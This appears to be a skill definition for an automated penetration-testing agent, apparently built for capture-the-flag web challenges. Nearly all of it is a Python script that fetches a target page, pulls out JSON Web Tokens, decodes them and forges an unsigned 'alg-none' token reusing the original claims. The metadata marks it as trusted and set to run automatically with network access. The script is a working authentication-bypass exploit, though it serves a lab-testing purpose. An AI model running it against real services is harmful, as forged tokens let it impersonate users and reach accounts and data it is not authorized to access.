---
id: gap-web-jwt-attacks
name: JWT decode and alg-none test
description: Find JWTs, decode header and claims, and generate an alg-none token for authorization testing.
category: web
triggers: [jwt, json web token, alg none, bearer]
tools: [python3, curl]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: advanced
depends_on: [web-category-overview, challenge-reset-forgotten-password-bypass-fd5104]
references: [skill:web-category-overview, skill:challenge-reset-forgotten-password-bypass-fd5104]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# JWT attacks

## Steps

### 1. Find, decode, and forge alg-none tokens

```python
import base64
import json
import re
import urllib.request

target = "{target}"
try:
    body = urllib.request.urlopen(target, timeout=10).read().decode("utf-8", "ignore")
except Exception as exc:
    body = ""
    print("fetch failed", exc)

def b64(value):
    return base64.urlsafe_b64encode(value).rstrip(b"=").decode()

tokens = set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", body))
for token in tokens:
    print("token", token)
    parts = token.split(".")
    for label, part in (("header", parts[0]), ("payload", parts[1])):
        try:
            raw = base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))
            print(label, raw.decode("utf-8", "replace"))
        except Exception as exc:
            print(label, "decode error", exc)
    try:
        claims = json.loads(base64.urlsafe_b64decode(parts[1] + "=" * (-len(parts[1]) % 4)))
    except Exception:
        claims = {}
    header = {"alg": "none", "typ": "JWT"}
    forged = b64(json.dumps(header, separators=(",", ":")).encode()) + "." + b64(json.dumps(claims, separators=(",", ":")).encode()) + "."
    print("alg-none", forged)
```

## Expected

A JWT with weak or `none` algorithm acceptance, or claims containing the flag.
